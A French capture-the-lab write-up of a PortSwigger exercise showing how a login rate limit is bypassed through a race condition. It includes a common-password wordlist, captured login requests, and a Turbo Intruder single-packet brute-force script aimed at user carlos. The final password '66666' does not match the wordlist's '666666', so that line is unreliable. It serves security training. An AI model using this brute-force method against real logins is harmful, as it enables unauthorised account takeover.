---
icon: stopwatch
---

# Contournement d’une limitation de débit via Race condition

### Bypassing rate limits via race conditions

{% embed url="https://portswigger.net/web-security/race-conditions/lab-race-conditions-bypassing-rate-limits" %}

Le mécanisme d’authentification met en place une **limitation du nombre de tentatives** afin d’empêcher les attaques par force brute.\
Cependant, **on observe** que cette protection peut être contournée à cause d’une **condition de course** lors du traitement des requêtes simultanées.

Objectif du lab :

* Exploiter la condition de course pour contourner la limitation.
* Retrouver le mot de passe de l’utilisateur **carlos**.
* Se connecter à l’application.
* Accéder au panneau d’administration.
* Supprimer l’utilisateur **carlos**.

#### Wordlist utilisée

```bash
123123
abc123
football
monkey
letmein
shadow
master
666666
qwertyuiop
123321
mustang
123456
password
12345678
qwerty
123456789
12345
1234
111111
1234567
dragon
1234567890
michael
x654321
superman
1qaz2wsx
baseball
7777777
121212
000000
```

#### Observation du mécanisme de connexion

Lors de l’envoi du formulaire de login, **on observe** qu’une requête POST est transmise avec les paramètres suivants :

* `csrf`
* `username`
* `password`

```bash
csrf=8SbZ2jaR8pdJ0Q4r0XNqmTeVk5GJHxsx&username=wiener&password=peter
```

<figure><img src="../../.gitbook/assets/{91986B8D-C9A8-4EC1-9DC7-784F1862BD68}.png" alt=""><figcaption></figcaption></figure>

Après plusieurs tentatives incorrectes consécutives, **on constate** l’apparition du message :

> _You have made too many incorrect login attempts. Please try again in XX seconds._

Cela confirme la présence d’un **rate limit côté serveur**.

<figure><img src="../../.gitbook/assets/{A0AE1E42-912C-4D1F-BAC2-22125D034AB0}.png" alt=""><figcaption></figcaption></figure>

#### Contournement par condition de course (tests manuels)

* Création d’un groupe “race condition”.

<figure><img src="../../.gitbook/assets/{9F6736E0-CEF6-4CF1-8CCF-D3D50F81654F}.png" alt=""><figcaption></figcaption></figure>

* Duplication de l’onglet **10 fois**.

<figure><img src="../../.gitbook/assets/{16D39E6B-E670-4B7B-8101-28CF71888128}.png" alt=""><figcaption></figcaption></figure>

* Envoi de toutes les requêtes **en parallèle**.

<figure><img src="../../.gitbook/assets/{698E9180-6F9C-4DE1-BC14-B5A276C5CAD9}.png" alt=""><figcaption></figcaption></figure>

Test :

```bash
csrf=ab5gEWlWPKDUCJCQAlxrxR42dLIhJCWR&username=wiener&password=test
```

Observation : en envoyant en parallèle, **le blocage ne se déclenche pas** dans ce cas.

<figure><img src="../../.gitbook/assets/{AB53F501-1E25-49E2-8397-ECA8A5AEADE8}.png" alt=""><figcaption></figcaption></figure>

#### Brute force parallèle sur carlos avec Turbo Intruder

* Installation / utilisation de l’extension **Turbo Intruder**.

<figure><img src="../../.gitbook/assets/{0A79D851-DC21-4F39-A224-B1164CA6FFF8}.png" alt=""><figcaption></figcaption></figure>

* Depuis la requête de login : **Send to Turbo Intruder**.

<figure><img src="../../.gitbook/assets/{A72871DD-FBA1-4E1B-A2E5-5140404D9120}.png" alt=""><figcaption></figcaption></figure>

* Choix du script **`race single packet attack.py`**.

<figure><img src="../../.gitbook/assets/{9F0CF1A4-47D8-4629-A43D-73672EC2D55E}.png" alt=""><figcaption></figcaption></figure>

* Copie de la wordlist dans le **clipboard**, puis exécution avec ce script :

```python
def queueRequests(target, wordlists):

    # if the target supports HTTP/2, use engine=Engine.BURP2 to trigger the single-packet attack
    # if they only support HTTP/1, use Engine.THREADED or Engine.BURP instead
    # for more information, check out https://portswigger.net/research/smashing-the-state-machine
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=1,
                           engine=Engine.BURP2
                           )


    passwords = wordlists.clipboard
    # the 'gate' argument withholds part of each request until openGate is invoked
    # if you see a negative timestamp, the server responded before the request was complete
    for password in passwords:
        engine.queue(target.req, password, gate='race1')

    # once every 'race1' tagged request has been queued
    # invoke engine.openGate() to send them in sync
    engine.openGate('race1')


def handleResponse(req, interesting):
    table.add(req)

```

#### Résultat observé

En testant toutes les valeurs en parallèle, on constate qu’un mot de passe renvoie un **code HTTP 302** (indicateur de succès de login).

<figure><img src="../../.gitbook/assets/{1B56FAA5-4826-41BC-8B5A-983EB19DBF5F}.png" alt=""><figcaption></figcaption></figure>

**“66666”** renvoie **302** (mot de passe candidat, à valider tel quel selon la valeur exacte testée).
